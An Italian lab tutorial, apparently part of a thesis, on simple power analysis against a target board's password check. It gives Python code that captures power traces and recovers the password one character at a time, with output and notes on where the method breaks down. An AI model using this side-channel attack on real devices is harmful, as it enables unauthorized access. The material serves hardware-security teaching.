# Analisi di potenza per il bypass di una password
***

Questo tutorial introduce come forzare un dispositivo determinando quando esegue determinate operazioni. Il target eseguirà un semplice controllo di password e verrà dimostrato come eseguire un'analisi di potenza base (SPA).

<br>

***
## 1) Raccolta delle tracce di potenza
***
Definiamo la funzione `cap_pass_trace()` per catturare le tracce:

```python
def cap_pass_trace(pass_guess):
    reset_target(scope)
    num_char = target.in_waiting()
    while num_char > 0:
        target.read(num_char, 10)
        time.sleep(0.01)
        num_char = target.in_waiting()

    scope.adc.samples = 3000
    scope.arm()
    target.write(pass_guess)
    ret = scope.capture()
    if ret:
        print('Timeout happened during acquisition')

    trace = scope.get_last_trace()
    return trace
```

<br>

***
## 2) Esplorazione
***
La password preimpostata sul target inizia con `h` ed è lunga 5 caratteri.
Per visualizzare le differenze di esecuzione per una password corretta vs. una errata, possiamo tracciarne le differenze.

Catturiamo e plottiamo la traccia per il carattere `h`:

```python
trace_h = cap_pass_trace("h\n")
import matplotlib.pylab as plt
plt.plot(trace_h, 'r')
plt.show()
```

Ecco una traccia indicativa:
> [!figure] ![[2_1_1.png]]

Facendo zoom, possiamo notare due percorsi di codice differenti presi dal microcontrollore in base alla correttezza del carattere elaborato:
> [!figure] ![[2_1_1_b 1.png]]

Se plottiamo l'invio di ogni possibile carattere della password possiamo notare come un carattere "outlier" (la lettera giusta) non segua il pattern di tutti gli altri.

```python
plt.figure()
LIST_OF_VALID_CHARACTERS = "abcdefghijklmnopqrstuvwxyz0123456789"

for char in LIST_OF_VALID_CHARACTERS:
    trace = cap_pass_trace("h" + char + "\n")
    plt.plot(trace[0:500])

plt.show()
```

> [!figure] ![[Pasted image 20260515185348.png]]

<br>

***
## 3) Automatizzare l'attacco contro un carattere
***
Per prima cosa attacchiamo un singolo carattere della password in maniera automatica. Lo faremo paragonando l'input corretto con uno palesemente sbagliato per la password (es. il byte nullo `0x00`).

```python
ref_trace = cap_pass_trace("\x00\n")[0:500]
fig = cw.plot(ref_trace)
other_trace = cap_pass_trace("c\n")[0:500]
fig *= cw.plot(other_trace)
fig
```

> [!figure] ![[2_1_2.png]]

Questo disegnerà una traccia con l'immissione di “\x00”, ovvero una password nulla! Si tratta di un carattere non valido, che sembra essere trattato come qualsiasi altra password non valida.

Rendiamo il tutto un po' più chiaro e tracciamo la differenza tra un riferimento noto e ogni altra acquisizione.

```python
# Lista dei caratteri validi
valid_chars = "abcdefghijklmnopqrstuvwxyz0123456789"

# Limito l'acquisizione a 500 samples
scope.adc.samples = 500

# Dizionario per salvare le trace
all_traces = {}

# Loop di acquisizione e plotting
for ch in valid_chars:
    trace = cap_pass_trace(ch + "\n")
    all_traces[ch] = trace        # salviamo nel dizionario
    print(f"Captured trace for char: {ch}")

# Mostriamo un riepilogo finale
print("\nTotale tracce catturate:", len(all_traces))
print("Chiavi salvate:", list(all_traces.keys()))
```

<br>

```output
Captured trace for char: a
Captured trace for char: b
Captured trace for char: c
Captured trace for char: d
Captured trace for char: e
Captured trace for char: f
Captured trace for char: g
Captured trace for char: h
Captured trace for char: i
Captured trace for char: j
Captured trace for char: k
Captured trace for char: l
Captured trace for char: m
Captured trace for char: n
Captured trace for char: o
Captured trace for char: p
Captured trace for char: q
Captured trace for char: r
Captured trace for char: s
Captured trace for char: t
Captured trace for char: u
Captured trace for char: v
Captured trace for char: w
Captured trace for char: x
Captured trace for char: y
Captured trace for char: z
Captured trace for char: 0
Captured trace for char: 1
Captured trace for char: 2
Captured trace for char: 3
Captured trace for char: 4
Captured trace for char: 5
Captured trace for char: 6
Captured trace for char: 7
Captured trace for char: 8
Captured trace for char: 9

Totale tracce catturate: 36
Chiavi salvate: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z', '0', '1', '2', '3', '4', '5', '6', '7', '8', '9']
```

> [!figure] ![[Pasted image 20260515190211.png]]

Qui possiamo notare molto facilmente le differenze nelle esecuzioni.

<br>

***
## 4) Eseguire l'attacco completo (versione alternativa)
***
Al posto di attaccare un singolo carattere, dobbiamo attaccare tutti e 5 i caratteri in sequenza. In questo esercizio, e' stata eseguita l'implementazione di un attacco piu' lungo per denotare quali sono i limiti dell'algoritmo, nel file [[Tesi Di Laurea/Lab_2.1B - Extra|Lab_2.1B - Extra]] sono state delineate le considerazioni alla radice del test.

(La password iniziale data era "h0px32918xxxxxxx")

```python
import numpy as np
 
# -------------------------------
# Lista dei caratteri validi nella password
# -------------------------------
valid_chars = "abcdefghijklmnopqrstuvwxyz0123456789"
 
# -------------------------------
# Numero di campioni ADC da acquisire per ogni trace
# Ridotto a 500 per velocizzare l'analisi e focalizzarsi sulla parte rilevante
# -------------------------------
scope.adc.samples = 500
 
# -------------------------------
# Variabile che terrà traccia della password indovinata finora
# -------------------------------
guessed_pwd = ""
 
# -------------------------------
# Loop principale: iteriamo per la lunghezza della password
# Qui supponiamo password di 5 caratteri
# -------------------------------
for i in range(16):
    # -------------------------------
    # Acquisizione della trace di riferimento
    # Combiniamo la parte della password già indovinata con un carattere sicuramente sbagliato ("\x00")
    # Questo ci serve come baseline per confrontare le differenze con i caratteri provati
    # -------------------------------
    ref_trace = np.array(cap_pass_trace(guessed_pwd + "\x00\n")[0:500])
 
    # Dizionario per salvare tutte le differenze tra trace provate e trace di riferimento
    diffs = {}
 
    # -------------------------------
    # Loop su tutti i caratteri validi
    # Per ogni carattere, catturiamo la trace e calcoliamo la differenza rispetto alla trace di riferimento
    # -------------------------------
    for character in valid_chars:
        # Cattura della trace per la password composta dalla parte già indovinata + il carattere provato
        trace = np.array(cap_pass_trace(guessed_pwd + character + "\n")[0:500])
        # Differenza calcolata come somma dei valori assoluti delle differenze tra trace correnti e trace di riferimento
        diff = np.sum(np.abs(trace - ref_trace))
        # Salviamo la differenza per il carattere corrente
        diffs[character] = diff
 
    # -------------------------------
    # Selezioniamo il carattere con la maggiore differenza rispetto alla trace di riferimento
    # Questo rappresenta il carattere più probabile della password in questa posizione
    # -------------------------------
    best_char = max(diffs, key=diffs.get)
    best_value = diffs[best_char]
 
    # Aggiorniamo la password indovinata finora con il carattere migliore trovato
    guessed_pwd += best_char
 
    # -------------------------------
    # Stampa informativa per capire l'andamento dell'attacco
    # Mostra il carattere scelto e il valore di differenza calcolato
    # -------------------------------
    print(f"[i={i}] Best char: {best_char}  diff={best_value}")
    print(f"Password finora: {guessed_pwd}")
 
# -------------------------------
# Password finale dopo tutte le iterazioni
# -------------------------------
print(f"Password finale: {guessed_pwd}")
```

<br>

```output
[i=0] Best char: h  diff=27.43359375
Password finora: h
[i=1] Best char: 0  diff=24.443359375
Password finora: h0
[i=2] Best char: p  diff=21.3232421875
Password finora: h0p
[i=3] Best char: x  diff=18.7509765625
Password finora: h0px
[i=4] Best char: 3  diff=15.6494140625
Password finora: h0px3
[i=5] Best char: 2  diff=12.919921875
Password finora: h0px32
[i=6] Best char: 9  diff=10.515625
Password finora: h0px329
[i=7] Best char: 1  diff=8.794921875
Password finora: h0px3291
[i=8] Best char: 8  diff=6.12109375
Password finora: h0px32918
[i=9] Best char: x  diff=4.46875
Password finora: h0px32918x
[i=10] Best char: z  diff=2.6064453125
Password finora: h0px32918xz
[i=11] Best char: j  diff=2.0966796875
Password finora: h0px32918xzj
[i=12] Best char: k  diff=2.244140625
Password finora: h0px32918xzjk
[i=13] Best char: 4  diff=2.2255859375
Password finora: h0px32918xzjk4
[i=14] Best char: f  diff=2.046875
Password finora: h0px32918xzjk4f
[i=15] Best char: y  diff=2.46484375
Password finora: h0px32918xzjk4fy
Password finale: h0px32918xzjk4fy
```

> [!note] Dopo una modifica all'algoritmo, il comportamento osservato cambia in due situazioni specifiche:
> 1. Se i sample considerati sono troppo pochi, e la password è troppo lunga, inizierà a considerare falsi positivi, per via dell'avvicinamento alla differenza = 0 (ovviamente, sulla soglia dello 0 troveremo rumore);
> 2. Se la password è piu' lunga di quanto la funzione nel firmware puo' leggere (in numero di caratteri), inizierà ad "allucinare", essendo che non leggerà piu' caratteri ma il rumore statico.